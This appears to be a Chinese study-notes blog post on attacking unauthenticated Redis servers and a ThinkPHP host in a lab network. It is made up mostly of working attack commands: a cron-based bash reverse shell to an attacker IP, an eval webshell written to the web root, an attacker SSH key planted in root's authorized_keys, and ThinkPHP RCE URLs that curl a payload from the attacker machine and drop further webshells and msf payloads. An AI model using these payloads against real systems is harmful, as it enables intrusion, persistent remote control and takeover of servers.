---
title: "内网常见漏洞：Redis"
description: "Redis 未授权访问的三种利用方式：计划任务反弹 Shell、写 webshell、写公私钥免密登录。"
pubDate: 2026-10-12
category: xuexi-biji
tags: ["Redis", "未授权访问", "内网"]
draft: false
---

## 一.Cron 计划任务反弹 Shell
![图 1](/images/neiwang-changjian-loudong/img-01.webp)

1.fscan扫描:
```
fscan -h 10.7.8.89  
```
![图 2](/images/neiwang-changjian-loudong/img-02.webp)

2.连接redis
```
redis-cli -h 10.7.8.89 -p 6379
```

我们并没有输入账号密码就能直接使用 redis 服务说明存在未授权漏洞:

![图 3](/images/neiwang-changjian-loudong/img-03.webp)

`INFO` 是 Redis 的一个服务器信息查询命令，用于查看 Redis 的运行状态、版本、内存使用情况、客户端连接数、持久化配置等信息。

在 CTF、靶场或授权渗透测试中，`INFO` 经常用于收集 Redis 服务的基本信息和判断安全配置。

3.
第一步:
```
flushall
```

第二步：查看 RDB 保存目录:
```
CONFIG GET dir
```
![图 4](/images/neiwang-changjian-loudong/img-04.webp)

第三步：查看 RDB 文件名:
```
CONFIG GET dbfilename
```
![图 5](/images/neiwang-changjian-loudong/img-05.webp)

第四步：查看 Redis 持久化状态:
```
INFO persistence
```
![图 6](/images/neiwang-changjian-loudong/img-06.webp)

第五步: 本地启动端口2233:
```
nc -nvlp 2233
```
![图 7](/images/neiwang-changjian-loudong/img-07.webp)

第六步:
```
set x "\n\n* * * * * /bin/bash -i >& /dev/tcp/192.168.195.215/2233 0>&1\n\n"
```
![图 8](/images/neiwang-changjian-loudong/img-08.webp)

第七步:
```
config set dbfilename 111.jsp
```
![图 9](/images/neiwang-changjian-loudong/img-09.webp)

第八步:
```
　save 
```

![图 10](/images/neiwang-changjian-loudong/img-10.webp)



## 二  webshell 实现RCE
![图 11](/images/neiwang-changjian-loudong/img-11.webp)

1.

```
fscan -h 10.3.4.106
```
![图 12](/images/neiwang-changjian-loudong/img-12.webp)

2.
```
redis-cli -h 10.3.4.106
```
![图 13](/images/neiwang-changjian-loudong/img-13.webp)

3.

第一步:
```
flushall
```


第二步:
```
config set dir /var/www/html
```

第三步:
```
config set dbfilename demo.php
```

第四步:
```
set x "\n\n<?php @eval($_POST[1]); ?>\n\n"
```

第五步:
```
save
```
![图 14](/images/neiwang-changjian-loudong/img-14.webp)

4.蚁剑连接:

浏览器输入ip:
```
10.3.4.106/demo.php
```
![图 15](/images/neiwang-changjian-loudong/img-15.webp)

![图 16](/images/neiwang-changjian-loudong/img-16.webp)

## 三.写公私钥连接:
![图 17](/images/neiwang-changjian-loudong/img-17.webp)

1.创建公私钥:
![图 18](/images/neiwang-changjian-loudong/img-18.webp)

2.查看公钥:
```
cat ./id_ed25519.pub 
```
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJiIroZthS3uSj9BrvgT35rCashQTAObGopJh1FL2BBu kali@kali

```
![图 19](/images/neiwang-changjian-loudong/img-19.webp)

3.
```
flushall
config set dir /root/.ssh/
config set dbfilename authorized_keys
set x "\n\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJiIroZthS3uSj9BrvgT35rCashQTAObGopJh1FL2BBu\n\n"
save
```

![图 20](/images/neiwang-changjian-loudong/img-20.webp)

4.使用私钥连接服务器:
```
ssh -i id_ed25519 root@10.3.4.122
```
需要在私钥所在目录输入指令

中间需要输入自己给私钥设置的密码:
```
Kali2026
```

![图 21](/images/neiwang-changjian-loudong/img-21.webp)


## 四 

1.全端口扫描:
![图 22](/images/neiwang-changjian-loudong/img-22.webp)
```
fscan -h 10.3.4.147 -p 1-65535
```
![图 23](/images/neiwang-changjian-loudong/img-23.webp)

```
http://10.3.4.141:38080/index.php?s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars%5B0%5D=system&vars%5B1%5D%5B%5D=curl http://kali的tun0ip:本地启的监听端口/1002.elf -o /tmp/1002
```

```
view-source:http://10.3.4.141:38080/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=echo%20%22%3C%3Fphp%20%40eval(%24_POST%5B1%5D)%3B%20%3F%3E%22%20%3E%20/var/www/html/bb.php   中间echo包含的是一句话木马
```

```
http://10.3.4.141:38080/index.php?s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars%5B0%5D=system&vars%5B1%5D%5B%5D=echo (msf生成的木马先用base64编码，再用URL编码) |base64 -d >/tmp/1002
```
